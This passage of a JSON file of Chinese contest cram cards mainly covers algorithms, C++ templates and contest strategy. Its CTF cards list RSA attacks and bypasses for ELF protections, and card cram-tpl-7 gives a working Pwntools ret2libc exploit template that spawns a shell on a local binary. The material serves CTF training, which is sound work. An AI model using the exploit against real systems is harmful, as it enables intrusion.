    "mnemonic": "区间零异或转前缀相等，最大异或对上 01-Trie，最大子集上线性基。",
    "pitfall": "01-Trie 查最大异或前必须先插入前缀 0（空前缀）。",
    "corpusId": "corpus-0016",
    "tags": [
      "异或",
      "01-Trie",
      "线性基"
    ]
  },
  {
    "id": "cram-cor-7",
    "category": "corollaries",
    "roi": "S",
    "chapterId": "ch2",
    "chapterLabel": "赛道 1–2 · 排列置换",
    "title": "排列最少相邻交换 vs 任意交换排序次数",
    "recallPrompt": "把一个排列排成升序，只允许相邻交换与允许任意两元素交换的最少次数各是多少？",
    "coreAnswer": "- 仅允许**相邻交换**：严格等于**逆序对总数**（树状数组 / 归并 $O(n\\log n)$）。\n- 允许**任意两位置交换**：严格等于 **$n - c$**，其中 $c$ 为置换分解出的环个数。",
    "mnemonic": "相邻交换数逆序，任意交换 n 减环。",
    "pitfall": "含重复元素求最少相邻交换时，相同值须保持原有相对顺序映射为排列。",
    "corpusId": "corpus-0015",
    "tags": [
      "逆序对",
      "置换环"
    ]
  },
  {
    "id": "cram-cor-8",
    "category": "corollaries",
    "roi": "A",
    "chapterId": "ch2",
    "chapterLabel": "赛道 1–2 · 偏序 Dilworth",
    "title": "Dilworth 定理：最少不升子序列划分 = 最长严格上升长度",
    "recallPrompt": "拦截导弹问题中，覆盖整个序列所需的最少不上升子序列个数等于什么？",
    "coreAnswer": "由 Dilworth 定理，偏序集最小链划分等于最大反链长度：最少**不上升**子序列划分数 = **最长严格上升**子序列长度 LIS；最少**严格下降**划分数 = **最长不降**子序列长度。",
    "mnemonic": "最少不升等于最长严升，反之对称互换。",
    "pitfall": "严格与非严格必须正好互补配对，切勿把严升和不降写反。",
    "corpusId": "corpus-0014",
    "tags": [
      "Dilworth",
      "LIS"
    ]
  },
  {
    "id": "cram-cor-9",
    "category": "corollaries",
    "roi": "A",
    "chapterId": "ch3",
    "chapterLabel": "赛道 3 · 天梯赛",
    "title": "二叉树三选二唯一还原与前后序不能唯一建树",
    "recallPrompt": "前序、中序、后序、层序两两组合，哪些能唯一还原二叉树？",
    "coreAnswer": "**必须包含中序**才能切分左右子树：前+中、后+中、层+中均可唯一还原；**前+后不能唯一还原**（单孩子节点无法区分左右），但前+后可唯一还原满二叉树（每个内部节点恰有 2 子）。",
    "mnemonic": "无中序不定左右，有中序三搭皆唯一。",
    "pitfall": "还原递归切分区间时务必核对左右子树长度 `leftSize = pos - inL`，不要用绝对下标乱减。",
    "corpusId": "corpus-0071",
    "tags": [
      "二叉树还原",
      "GPLT"
    ]
  },
  {
    "id": "cram-cor-10",
    "category": "corollaries",
    "roi": "A",
    "chapterId": "ch6",
    "chapterLabel": "赛道 6 · CPU",
    "title": "五级流水线数据冒险与 Load-Use 必停 1 拍结论",
    "recallPrompt": "经典 IF-ID-EX-MEM-WB 五级流水线中，哪些冒险能靠前递零停顿化解，哪种必须插 1 个气泡？",
    "coreAnswer": "ALU 到 ALU 的 RAW 冒险可从 EX/MEM 与 MEM/WB 直接前递到 EX 级输入端实现 **0 停顿**；但前一条是 **`Load` 指令**且下一条紧接着在 EX 级用到加载寄存器（Load-Use 冒险），因为数据在 MEM 级末才读出，必须硬件互锁**停顿 1 拍**再从 MEM/WB 前递。",
    "mnemonic": "ALU 前递零停顿，Load-Use 必插一气泡。",
    "pitfall": "若同时命中 EX/MEM 与 MEM/WB 同一目的寄存器，必须优先前递更新的 EX/MEM 级结果。",
    "corpusId": "corpus-0093",
    "tags": [
      "流水线",
      "龙芯杯",
      "前递"
    ]
  },
  {
    "id": "cram-cor-11",
    "category": "corollaries",
    "roi": "A",
    "chapterId": "ch8",
    "chapterLabel": "赛道 8 · CTF",
    "title": "RSA 经典五类弱参数一眼秒判表",
    "recallPrompt": "拿到一道 RSA 密码题，如何 3 秒从 $(N, e, c)$ 特征识别攻击手法？",
    "coreAnswer": "- $e = 3$ 且 $m^3 < N$：直接开整数立方根。\n- 两组同 $N$ 不同互质 $e_1, e_2$：共模攻击 ExGCD。\n- 多组不同 $N_i$ 同小 $e$：Hastad 广播中国剩余定理开 $e$ 次根。\n- $e$ 极大接近 $N$（即 $d < \\frac{1}{3}N^{1/4}$）：Wiener 连分数攻击。\n- $p, q$ 极接近：Fermat 平方差分解。",
    "mnemonic": "小e开根、同N共模、多N广播、大e连分、近pq费马。",
    "pitfall": "遇到 $N$ 仅 100 位以内十进制数直接先用 Factordb 或 YAFU 分解检验。",
    "corpusId": "corpus-0106",
    "problemId": "prob-ch8-2",
    "tags": [
      "RSA",
      "Crypto"
    ]
  },
  {
    "id": "cram-cor-12",
    "category": "corollaries",
    "roi": "A",
    "chapterId": "ch9",
    "chapterLabel": "赛道 9 · 软件测试",
    "title": "PITest 五大高频变异算子对症杀伤法",
    "recallPrompt": "如何专门针对边界、算术、取反、删调用与改返回值五类 PITest 变异体设计用例？",
    "coreAnswer": "- 边界变异 `<` -> `<=`：必测恰好相等点。\n- 算术变异 `+` -> `-` / `*` -> `/`：避开 `0, 1, 2`，选非对称数如 `3, 5`。\n- 条件取反：确保真假两路返回不同可观测值。\n- 删除 `void` 调用：调用后检查对象内部状态或后续 getter。\n- 改返回值：每条路径必须精确 `assertEquals`。",
    "mnemonic": "临界测等号，算术避零一二，void 查状态，返回全精确。",
    "pitfall": "只跑代码不 assert 是软件测试大赛丢分头号原因。",
    "corpusId": "corpus-0111",
    "problemId": "prob-ch9-1",
    "tags": [
      "PITest",
      "变异杀伤"
    ]
  },
  {
    "id": "cram-con-1",
    "category": "conclusions",
    "roi": "S",
    "chapterId": "ch2",
    "chapterLabel": "算法总表",
    "title": "竞赛高频区间数据结构选型全维对照表",
    "recallPrompt": "树状数组、ST 表、普通线段树、主席树与分块/莫队分别在什么场景最优？",
    "coreAnswer": "按修改类型、查询类型与离线条件 3 秒选定最省代码量且不超时的结构。",
    "table": {
      "headers": [
        "数据结构",
        "修改",
        "查询",
        "代码量",
        "最佳场景"
      ],
      "rows": [
        [
          "前缀和 / 差分",
          "静态 / 离线",
          "$O(1)$",
          "5 行",
          "无在线混合改查的区间和"
        ],
        [
          "树状数组 BIT",
          "单点 $O(\\log n)$",
          "前缀 $O(\\log n)$",
          "12 行",
          "逆序对、动态单点加前缀和"
        ],
        [
          "ST 表",
          "不支持",
          "静态 RMQ $O(1)$",
          "15 行",
          "静态区间极值与 GCD 多次查"
        ],
        [
          "懒标记线段树",
          "区间 $O(\\log n)$",
          "区间 $O(\\log n)$",
          "45 行",
          "复杂区间修改、线段树上二分"
        ],
        [
          "可持久化主席树",
          "历史版本",
          "静态区间第 $k$ 小",
          "40 行",
          "区间第 $k$ 大、历史回溯"
        ],
        [
          "离线莫队",
          "无 / 带修",
          "$O(n\\sqrt{n})$",
          "35 行",
          "区间不同数个数等难合并信息"
        ]
      ]
    },
    "mnemonic": "前缀静态、树状单点、ST 静态极值、线段万能、主席第 k 小、莫队离线。",
    "pitfall": "树状数组无法维护不具可减性的动态区间 `max`（单点变小无法撤销）。",
    "corpusId": "corpus-0016",
    "tags": [
      "数据结构选型",
      "对照表"
    ]
  },
  {
    "id": "cram-con-2",
    "category": "conclusions",
    "roi": "S",
    "chapterId": "ch2",
    "chapterLabel": "算法总表",
    "title": "图论最短路与最小生成树算法全维对照",
    "recallPrompt": "Dijkstra、0-1 BFS、Bellman-Ford、Floyd、Prim 与 Kruskal 的适用边界与复杂度？",
    "coreAnswer": "根据边权正负、图稠密程度与单源/全源需求直接定型。",
    "table": {
      "headers": [
        "算法",
        "边权要求",
        "时间复杂度",
        "典型适用"
      ],
      "rows": [
        [
          "BFS",
          "全为 1",
          "$O(V+E)$",
          "无权图最短步数"
        ],
        [
          "0-1 BFS 双端队列",
          "仅 0 或 1",
          "$O(V+E)$",
          "0 压队头、1 压队尾，比堆更快"
        ],
        [
          "堆优化 Dijkstra",
          "全非负",
          "$O((V+E)\\log V)$",
          "稀疏非负权单源最短路"
        ],
        [
          "Bellman-Ford / SPFA",
          "允许负权",
          "$O(VE)$",
          "负环检测、差分约束"
        ],
        [
          "Floyd-Warshall",
          "无负环",
          "$O(V^3)$",
          "$V \\le 500$ 全源最短路 / 传递闭包"
        ],
        [
          "Kruskal + DSU",
          "任意实权",
          "$O(E\\log E)$",
          "稀疏图最小生成树首选"
        ]
      ]
    },
    "mnemonic": "全一 BFS、零一双端、非负堆迪、负权 BF、小图 Floyd、稀疏 Kruskal。",
    "pitfall": "0-1 BFS 与 Dijkstra 同样需要在队头判断过期状态跳过重复松弛。",
    "corpusId": "corpus-0014",
    "tags": [
      "最短路",
      "MST",
      "对照表"
    ]
  },
  {
    "id": "cram-con-3",
    "category": "conclusions",
    "roi": "S",
    "chapterId": "ch2",
    "chapterLabel": "算法总表",
    "title": "字符串核心算法选型对照表",
    "recallPrompt": "单模匹配、多模匹配、最长回文子串与本质不同子串计数各该用什么算法？",
    "coreAnswer": "避免在多模式匹配中循环跑 KMP 导致超时。",
    "table": {
      "headers": [
        "任务",
        "最优算法",
        "复杂度",
        "注意点"
      ],
      "rows": [
        [
          "单模式匹配 / 循环节",
          "KMP / Z 函数",
          "$O(n+m)$",
          "最小循环节 $n - \\pi[n-1]$"
        ],
        [
          "子串相等 $O(1)$ 判定",
          "双模多项式哈希",
          "$O(n)$ 预处理",
          "随机底数防卡碰撞"
        ],
        [
          "多模式串同时匹配",
          "AC 自动机",
          "$O(\\sum |s| + |T|)$",
          "按 Fail 树拓扑汇总出现次数"
        ],
        [
          "全部最长回文子串",
          "Manacher",
          "$O(n)$",
          "插入 `#` 统一奇偶长度"
        ],
        [
          "本质不同子串 / 出现次数",
          "后缀自动机 SAM",
          "$O(n)$",
          "节点数开 $2n$，状态数 $\\sum (len[u]-len[link[u]])$"
        ]
      ]
    },
    "mnemonic": "单串 KMP，多串 AC，判等双哈希，回文马拉车，子串计数 SAM。",
    "pitfall": "AC 自动机若每次沿 fail 链暴力向上跳而不做拓扑汇总，在全 `'a'` 串上会退化为 $O(n^2)$。",
    "corpusId": "corpus-0017",
    "tags": [
      "字符串",
      "KMP",
      "AC自动机",
      "SAM"
    ]
  },
  {
    "id": "cram-con-4",
    "category": "conclusions",
    "roi": "S",
    "chapterId": "ch8",
    "chapterLabel": "赛道 8 · CTF",
    "title": "CTF ELF 二进制四大保护机制与绕过策略总表",
    "recallPrompt": "NX、Canary、PIE、Full RELRO 各保护什么？对应的经典绕过思路是什么？",
    "coreAnswer": "拿到 Pwn 题第一条命令 `checksec --file=./pwn`，看表定方向。",
    "table": {
      "headers": [
        "保护机制",
        "防御效果",
        "经典绕过手段"
      ],
      "rows": [
        [
          "NX (DEP)",
          "栈与堆不可执行 Shellcode",
          "ROP / ret2libc 复用已有可执行代码段"
        ],
        [
          "Canary",
          "返回地址前插随机金丝雀值防连续覆盖",
          "格式化字符串泄露 Canary / 逐字节爆破 (fork)"
        ],
        [
          "PIE",
          "程序代码段与全局变量地址随机化",
          "泄露栈上返回地址算出程序基址 (低 12 位页内偏移不变)"
        ],
        [
          "Full RELRO",
          "GOT 表启动后只读不可改写",
          "不改 GOT，改打栈上返回地址或 libc 内部控制流"
        ]
      ]
    },
    "mnemonic": "NX 上 ROP，Canary 先泄露，PIE 看低 12 位偏移，Full RELRO 绕开 GOT。",
    "pitfall": "Canary 最低字节固定为 `\\x00` 截断字符串打印，覆盖其低字节可借 `puts` 连带泄出高 7 字节。",
    "corpusId": "corpus-0106",
    "tags": [
      "Pwn",
      "checksec",
      "保护机制"
    ]
  },
  {
    "id": "cram-con-5",
    "category": "conclusions",
    "roi": "A",
    "chapterId": "ch6",
    "chapterLabel": "赛道 6 · 系统能力",
    "title": "数据库隔离级别与并发异常对应表（Rucbase）",
    "recallPrompt": "读未提交、读已提交、可重复读与可串行化分别能阻止哪些并发异常？",
    "coreAnswer": "数据库赛道 MVCC 事务并发控制设计的核心规范对照。",
    "table": {
      "headers": [
        "隔离级别",
        "脏读",
        "不可重复读",
        "幻读",
        "实现机制要点"
      ],
      "rows": [
        [
          "Read Uncommitted",
          "可能",
          "可能",
          "可能",
          "无读锁"
        ],
        [
          "Read Committed",
          "阻止",
          "可能",
          "可能",
          "每条语句新建 ReadView"
        ],
        [
          "Repeatable Read",
          "阻止",
          "阻止",
          "MVCC 快照读阻止",
          "事务开启时固定一份 ReadView"
        ],
        [
          "Serializable",
          "阻止",
          "阻止",
          "阻止",
          "2PL 范围间隙锁或 SSI 冲突检测"
        ]
      ]
    },
    "mnemonic": "RC 每句新视图防脏读，RR 整事务一视图防不可重复读，串行加范围锁防幻读。",
    "pitfall": "MVCC 下 `UPDATE` 属于当前读，即使在 RR 下也会读最新已提交版本并加写锁防丢失更新。",
    "corpusId": "corpus-0092",
    "tags": [
      "数据库",
      "MVCC",
      "隔离级别"
    ]
  },
  {
    "id": "cram-con-6",
    "category": "conclusions",
    "roi": "A",
    "chapterId": "ch7",
    "chapterLabel": "赛道 7 · PAC",
    "title": "OpenMP 三大循环调度策略对比（static / dynamic / guided）",
    "recallPrompt": "计算负载均匀、严重不均、逐步递减时，OpenMP `schedule` 分别选哪种？",
    "coreAnswer": "按迭代耗时方差选择调度策略，在负载均衡与调度开销间取得最佳点。",
    "table": {
      "headers": [
        "策略",
        "划分方式",
        "调度开销",
        "适用场景"
      ],
      "rows": [
        [
          "`static`",
          "编译/启动时均分块",
          "最低",
          "矩阵乘、规则 Stencil 等均匀计算"
        ],
        [
          "`dynamic, chunk`",
          "线程算完动态领新块",
          "较高",
          "稀疏矩阵、光线追踪等极度不均负载"
        ],
        [
          "`guided`",
          "块大小从大到小指数递减",
          "中等",
          "兼顾低开销与尾段负载均衡"
        ]
      ]
    },
    "mnemonic": "均匀用 static，乱差用 dynamic 配 chunk，折中用 guided。",
    "pitfall": "`dynamic` 不指定 `chunk` 时默认 `chunk=1`，百万级短循环会导致原子派发开销吞噬全部并行收益。",
    "corpusId": "corpus-0099",
    "tags": [
      "OpenMP",
      "schedule",
      "PAC"
    ]
  },
  {
    "id": "cram-tpl-1",
    "category": "templates",
    "roi": "S",
    "chapterId": "ch1",
    "chapterLabel": "C++20 起手式",
    "title": "竞赛标准主框架 + 防 CF 碰撞自定义哈希",
    "recallPrompt": "默写关闭流同步、64 位整型别名与基于 `splitmix64` 的 `CustomHash` 结构体。",
    "coreAnswer": "每场 ICPC/CCPC/CF/百度之星开场 30 秒必敲脚手架，兼具高速 IO 与防反哈希安全。",
    "code": "#include <bits/stdc++.h>\nusing namespace std;\nusing i64 = long long;\nusing u64 = unsigned long long;\n\nstruct CustomHash {\n    static u64 splitmix64(u64 x) {\n        x += 0x9e3779b97f4a7c15ULL;\n        x = (x ^ (x >> 30)) * 0xbf58476d1ce4e5b9ULL;\n        x = (x ^ (x >> 27)) * 0x94d049bb133111ebULL;\n        return x ^ (x >> 31);\n    }\n    size_t operator()(u64 x) const {\n        static const u64 R = chrono::steady_clock::now().time_since_epoch().count();\n        return splitmix64(x + R);\n    }\n};\n\nint main() {\n    ios::sync_with_stdio(false);\n    cin.tie(nullptr);\n    int T = 1; // cin >> T;\n    while (T--) { /* solve */ }\n}",
    "mnemonic": "关同步、解绑定、乱序表必挂随机 splitmix64。",
    "pitfall": "交互题输出后切记显式 `cout.flush()`。",
    "corpusId": "corpus-0015",
    "topicId": "topic-stress-cpp-io",
    "tags": [
      "C++20",
      "CustomHash",
      "IO"
    ]
  },
  {
    "id": "cram-tpl-2",
    "category": "templates",
    "roi": "S",
    "chapterId": "ch2",
    "chapterLabel": "图论与并查集",
    "title": "路径压缩 + 按秩合并并查集 DSU 骨架",
    "recallPrompt": "默写带连通块大小维护的精简 DSU 结构体。",
    "coreAnswer": "Kruskal、连通性维护、离线倒序加边与启发式合并的通用基石。",
    "code": "struct DSU {\n    vector<int> fa, sz;\n    DSU(int n) : fa(n + 1), sz(n + 1, 1) { iota(fa.begin(), fa.end(), 0); }\n    int find(int x) { return fa[x] == x ? x : fa[x] = find(fa[x]); }\n    bool unite(int a, int b) {\n        a = find(a); b = find(b);\n        if (a == b) return false;\n        if (sz[a] < sz[b]) swap(a, b);\n        fa[b] = a; sz[a] += sz[b];\n        return true;\n    }\n};",
    "mnemonic": "iota 初始化、find 递归压路径、unite 按小并大顺手返 bool。",
    "pitfall": "若需支持撤销操作，必须去掉 `find` 里的路径压缩仅保留按秩合并。",
    "corpusId": "corpus-0016",
    "topicId": "topic-ds-segtree-dsu",
    "tags": [
      "DSU",
      "并查集"
    ]
  },
  {
    "id": "cram-tpl-3",
    "category": "templates",
    "roi": "S",
    "chapterId": "ch3",
    "chapterLabel": "图论核心",
    "title": "堆优化 Dijkstra 最短路标准骨架",
    "recallPrompt": "默写小根堆 Dijkstra 完整循环，含防重复展开判断。",
    "coreAnswer": "非负权最短路唯一主力写法，严防重复松弛超时。",
    "code": "constexpr i64 INF = 1LL << 60;\nvector<i64> dist(n + 1, INF);\npriority_queue<pair<i64, int>, vector<pair<i64, int>>, greater<>> pq;\ndist[s] = 0; pq.push({0, s});\nwhile (!pq.empty()) {\n    auto [d, u] = pq.top(); pq.pop();\n    if (d > dist[u]) continue;\n    for (auto [v, w] : adj[u]) {\n        if (d + w < dist[v]) {\n            dist[v] = d + w;\n            pq.push({dist[v], v});\n        }\n    }\n}",
    "mnemonic": "小根堆存 (dist, u)，出队首行判 d > dist[u] 跳过。",
    "pitfall": "默认 `priority_queue` 是大根堆，切勿漏写 `greater<>`。",
    "corpusId": "corpus-0072",
    "problemId": "prob-ch3-1",
    "topicId": "topic-graph-dijkstra-tarjan",
    "tags": [
      "Dijkstra",
      "最短路"
    ]
  },
  {
    "id": "cram-tpl-4",
    "category": "templates",
    "roi": "S",
    "chapterId": "ch2",
    "chapterLabel": "数据结构",
    "title": "树状数组 Fenwick 单点加与区间查骨架",
    "recallPrompt": "默写 1-based 树状数组 `add`、`sum` 与区间和查询。",
    "coreAnswer": "10 行代码实现 $O(\\log n)$ 单点修改与区间查询，常数极低。",
    "code": "struct BIT {\n    int n; vector<i64> t;\n    BIT(int n) : n(n), t(n + 1, 0) {}\n    void add(int i, i64 v) { for (; i <= n; i += i & -i) t[i] += v; }\n    i64 sum(int i) const { i64 r = 0; for (; i > 0; i -= i & -i) r += t[i]; return r; }\n    i64 range(int l, int r) const { return sum(r) - sum(l - 1); }\n};",
    "mnemonic": "add 向上加 lowbit，sum 向下减 lowbit，下标从 1 起步。",
    "pitfall": "传入 `i = 0` 会无限死循环，离散化数组记得整体 `+1`。",
    "corpusId": "corpus-0016",
    "topicId": "topic-ds-segtree-dsu",
    "tags": [
      "树状数组",
      "BIT"
    ]
  },
  {
    "id": "cram-tpl-5",
    "category": "templates",
    "roi": "S",
    "chapterId": "ch2",
    "chapterLabel": "数论核心",
    "title": "快速幂、阶乘逆元与组合数 $O(1)$ 查询骨架",
    "recallPrompt": "默写模质数快速幂与线性逆元阶乘预处理。",
    "coreAnswer": "所有组合计数题通用预处理骨架，线性构建后 $O(1)$ 查任意 $\\binom{n}{k}$。",
    "code": "i64 qpow(i64 a, i64 b, i64 m = MOD) {\n    i64 r = 1; a %= m;\n    for (; b; b >>= 1, a = a * a % m) if (b & 1) r = r * a % m;\n    return r;\n}\n// 预处理 fac[0..N], invf[0..N]:\nfac[0] = 1;\nfor (int i = 1; i <= N; ++i) fac[i] = fac[i - 1] * i % MOD;\ninvf[N] = qpow(fac[N], MOD - 2);\nfor (int i = N; i >= 1; --i) invf[i - 1] = invf[i] * i % MOD;\nauto C = [&](int n, int k) -> i64 {\n    return (k < 0 || k > n) ? 0 : fac[n] * invf[k] % MOD * invf[n - k] % MOD;\n};",
    "mnemonic": "正推阶乘，末项快速幂求逆，倒推全表逆元仅需 O(N)。",
    "pitfall": "只求一次 `qpow(fac[N], MOD-2)` 再倒推，比逐项求逆快 $\\log M$ 倍。",
    "corpusId": "corpus-0016",
    "topicId": "topic-dp-math-string",
    "tags": [
      "快速幂",
      "组合数",
      "逆元"
    ]
  },
  {
    "id": "cram-tpl-6",
    "category": "templates",
    "roi": "S",
    "chapterId": "ch2",
    "chapterLabel": "图论连通性",
    "title": "Tarjan 有向图强连通分量 SCC 缩点骨架",
    "recallPrompt": "默写 Tarjan `dfn`/`low`/栈维护与弹栈标号核心代码。",
    "coreAnswer": "有向图缩点变 DAG 的必背板子，缩点后直接做拓扑排序或最长路 DP。",
    "code": "void tarjan(int u) {\n    dfn[u] = low[u] = ++timer;\n    st.push_back(u); inSt[u] = 1;\n    for (int v : adj[u]) {\n        if (!dfn[v]) { tarjan(v); low[u] = min(low[u], low[v]); }\n        else if (inSt[v]) low[u] = min(low[u], dfn[v]);\n    }\n    if (low[u] == dfn[u]) {\n        ++sccCnt;\n        while (true) {\n            int x = st.back(); st.pop_back(); inSt[x] = 0;\n            comp[x] = sccCnt;\n            if (x == u) break;\n        }\n    }\n}",
    "mnemonic": "未访递推取 low，在栈返祖取 dfn，相等即根弹至己。",
    "pitfall": "若图不连通，外层必须遍历 `1..n` 对所有 `!dfn[i]` 调用 `tarjan(i)`。",
    "corpusId": "corpus-0016",
    "topicId": "topic-graph-dijkstra-tarjan",
    "tags": [
      "Tarjan",
      "SCC"
    ]
  },
  {
    "id": "cram-tpl-7",
    "category": "templates",
    "roi": "A",
    "chapterId": "ch8",
    "chapterLabel": "赛道 8 · Pwn",
    "title": "Pwntools 两阶段 ret2libc 最小模板",
    "recallPrompt": "默写 Pwntools 泄露 `puts@got` 计算 libc 基址并二段对齐打 `system` 的 Python 骨架。",
    "coreAnswer": "CISCN 与强网杯 Pwn 栈溢出标准脚本结构。",
    "code": "from pwn import *\ncontext(arch='amd64', os='linux', log_level='info')\nio = process('./vuln')\nelf, libc = ELF('./vuln'), ELF('./libc.so.6')\nrop = ROP(elf)\npop_rdi, ret = rop.find_gadget(['pop rdi', 'ret'])[0], rop.find_gadget(['ret'])[0]\n\np1 = flat(b'A' * offset, pop_rdi, elf.got['puts'], elf.plt['puts'], elf.sym['main'])\nio.sendline(p1)\nleak = u64(io.recvline().strip().ljust(8, b'\\x00'))\nbase = leak - libc.sym['puts']\n\np2 = flat(b'A' * offset, ret, pop_rdi, base + next(libc.search(b'/bin/sh')), base + libc.sym['system'])\nio.sendline(p2)\nio.interactive()",
    "mnemonic": "一段泄 GOT 回 main，二段补 ret 对齐调 system。",
    "pitfall": "若泄露函数输出包含提示前缀，需先 `recvuntil` 对齐后再截 6 字节地址。",
    "corpusId": "corpus-0106",
    "problemId": "prob-ch8-1",
    "tags": [
      "Pwntools",
      "ROP",
      "Pwn"
    ]
  },
  {
    "id": "cram-tpl-8",
    "category": "templates",
    "roi": "A",
    "chapterId": "ch9",
    "chapterLabel": "赛道 9 · 测试",
    "title": "JUnit 5 参数化边界测试与异常断言骨架",
    "recallPrompt": "默写使用 `@ParameterizedTest`、`@CsvSource` 与 `assertThrows` 的 JUnit 5 标准测试类。",
    "coreAnswer": "软件测试大赛快速铺满分支、临界点与异常路径的高效写法。",
    "code": "import static org.junit.jupiter.api.Assertions.*;\nimport org.junit.jupiter.api.Test;\nimport org.junit.jupiter.params.ParameterizedTest;\nimport org.junit.jupiter.params.provider.CsvSource;\n\nclass DiscountTest {\n    @ParameterizedTest\n    @CsvSource({\"0,true,0\", \"99,true,99\", \"100,false,100\", \"100,true,80\"})\n    void testNormalAndBoundary(int amt, boolean vip, int expected) {\n        assertEquals(expected, new Billing().calcDiscount(amt, vip));\n    }\n    @Test\n    void testNegativeThrows() {\n        assertThrows(IllegalArgumentException.class, () -> new Billing().calcDiscount(-1, false));\n    }\n}",
    "mnemonic": "CsvSource 批量打穿边界点，assertThrows 锁死异常路径。",
    "pitfall": "浮点结果用 `assertEquals(expected, actual, 1e-6)` 指定误差容限。",
    "corpusId": "corpus-0111",
    "problemId": "prob-ch9-1",
    "tags": [
      "JUnit5",
      "软件测试"
    ]
  },
  {
    "id": "cram-play-1",
    "category": "playbooks",
    "roi": "S",
    "chapterId": "ch1",
    "chapterLabel": "ICPC / CCPC",
    "title": "ICPC / CCPC 五小时三人一机抢牌节奏套路",
    "recallPrompt": "三人组队开场 0–30 分、30–180 分、180–240 分、封榜最后 60 分钟各应执行什么固定动作？",
    "coreAnswer": "1. **0–30 分**：三人拆题册各看 4 题，盯榜单找首杀签到题，键盘手写头模板并秒切 2 道签到。\n2. **30–180 分**：严禁三人围观写代码；一人写已想通的题，两人纸上推中档题并造边界样例。\n3. **180–240 分**：WA 超过两次必须打印代码下机手查，让出机时给已想通的新题。\n4. **封榜 60 分**：优先收尾最接近 AC 的 1 至 2 题，最后 20 分钟不再开全新大模拟。",
    "mnemonic": "开场抢签到，中段保机时，两错打印下机，封榜死磕准过题。",
    "pitfall": "卡在一道实现细节题上霸占电脑超过 1 小时是区域赛打铁第一元凶。",
    "corpusId": "corpus-0016",
    "problemId": "prob-ch1-1",
    "tags": [
      "ICPC",
      "赛场策略"
    ]
  },
  {
    "id": "cram-play-2",
    "category": "playbooks",
    "roi": "S",
    "chapterId": "ch3",
    "chapterLabel": "天梯赛 GPLT",
    "title": "天梯赛三小时 200+ 分个人国一实战节奏",
    "recallPrompt": "天梯赛三小时如何分段拿满 L1、L2 并从 L3 抠出关键部分分？",
    "coreAnswer": "1. **0–35 分**：L1-1 至 L1-8 全部过一遍，L1 稳保 90–100 分彻底跨过 60 分解锁线。\n2. **35–130 分**：逐一攻克 4 道 L2，遇到静态链表/二叉树/Dijkstra 直接默敲成熟模板，L2 目标 75–100 分。\n3. **130–180 分**：通读 3 道 L3，先用 20 分钟给每道 L3 写出暴力或小数据特判抢 10–15 分部分分，剩余时间全力冲刺 1 道 L3 正解。",
    "mnemonic": "半小时锁 L1，九十分钟吃 L2，最后先骗 L3 部分分再冲正解。",
    "pitfall": "哪怕某道 L1-8 超级恶心也不要卡超 15 分钟，先过 60 分去拿高性价比 L2 分数再回头。",
    "corpusId": "corpus-0065",
    "topicId": "topic-gplt-speedrun",
    "tags": [
      "天梯赛",
      "冲分节奏"
    ]
  },
  {
    "id": "cram-play-3",
    "category": "playbooks",
    "roi": "S",
    "chapterId": "ch4",
    "chapterLabel": "百度之星",
    "title": "百度之星 3 小时单兵稳分与防罚时流程",
    "recallPrompt": "个人 3 小时 8 题赛制下，如何做到少 WA、高过题数？",
    "coreAnswer": "1. 开场 10 分钟通读全卷并盯榜，按过题数从高到低切题。\n2. 中档思维题动手写代码前先用小样例手推验证充分必要条件，防假贪心。\n3. 交题前固定 20 秒检查清单：多测是否清空、`long long` 是否防溢出、数组大小是否多留 10、模减法是否 `+ MOD`。\n4. WA 一次立即写 10 行暴力脚本小数据对拍找反例。",
    "mnemonic": "看榜定序、手推防假贪、交前四查、一错即对拍。",
    "pitfall": "在单兵赛里连续盲改提交 4 次罚时 80 分钟会直接跌出奖牌区。",
    "corpusId": "corpus-0081",
    "problemId": "prob-ch4-1",
    "tags": [
      "百度之星",
      "单兵策略"
    ]
  },
  {
    "id": "cram-play-4",
    "category": "playbooks",
    "roi": "S",
    "chapterId": "ch5",
    "chapterLabel": "华为软挑",
    "title": "华为软挑 14 天工程迭代冲榜四步法",
    "recallPrompt": "拿到长达十几页的华为软挑任务书后，如何高效推进从 0 到省前十/国奖？",
    "coreAnswer": "1. **Day 1–2**：写完严格合法的最小 Baseline 跑通官方判题器，搭好批量数据回测与日志画图脚本。\n2. **Day 3–6**：可视化分析判题器扣分大头（如空跑步数、超时丢弃率、磁盘碎片率），针对最大瓶颈重构核心策略。\n3. **Day 7–11**：叠加启发式局部搜索与多场景自适应参数，切忌对单样例死调魔数。\n4. **Day 12–14**：压测极端输入边界、关调试日志、`-O3` 扁平化热点循环消除超时风险。",
    "mnemonic": "两日通基线、看图找瓶颈、通用策略优先、收官压极端。",
    "pitfall": "未搭本地自动化评测脚本就手改参数，极易越改越倒退。",
    "corpusId": "corpus-0086",
    "problemId": "prob-ch5-1",
    "tags": [
      "华为软挑",
      "冲榜流程"
    ]
  },
  {
    "id": "cram-play-5",
    "category": "playbooks",
    "roi": "S",
    "chapterId": "ch6",
    "chapterLabel": "系统能力大赛",
    "title": "NSCSCC 系统能力大赛四个月里程碑打法",
    "recallPrompt": "如何合理规划系统能力大赛从立项、初赛功能全通到决赛性能冲榜的节奏？",
    "coreAnswer": "1. **准备期（1–3 月）**：全队精读赛题规程并跑通官方基础测例仓库与 CI 自动化脚本。\n2. **功能期（4–5 月）**：每周定小目标打通核心模块（OS 进程+虚存+文件系统 / 编译器前端+线性扫描 / DB 存储+索引+执行器 / CPU 单周期+五级流水），确保功能测例 100% 绿灯。\n3. **性能期（6–7 月）**：在全功能回归测试保护下叠加高阶优化（COW、SSA+LICM、MVCC+查询优化、Cache+双发射），每加一项立即跑全量回归。",
    "mnemonic": "先保功能全绿灯，再带回归叠优化，文档架构同步留档。",
    "pitfall": "功能测例尚未全通就贸然大改架构引入玄学并发或优化 Bug，极易错过初赛截稿。",
    "corpusId": "corpus-0089",
    "topicId": "topic-nscscc-systems",
    "tags": [
      "NSCSCC",
      "里程碑"
    ]
  },
  {
    "id": "cram-play-6",
    "category": "playbooks",
    "roi": "A",
    "chapterId": "ch7",
    "chapterLabel": "并行计算 PAC",
    "title": "PAC 高性能计算五层逐级加速实操套路",
    "recallPrompt": "拿到一份原始串行 C/Fortran 科学计算代码后，按哪五层顺序优化最稳妥？",
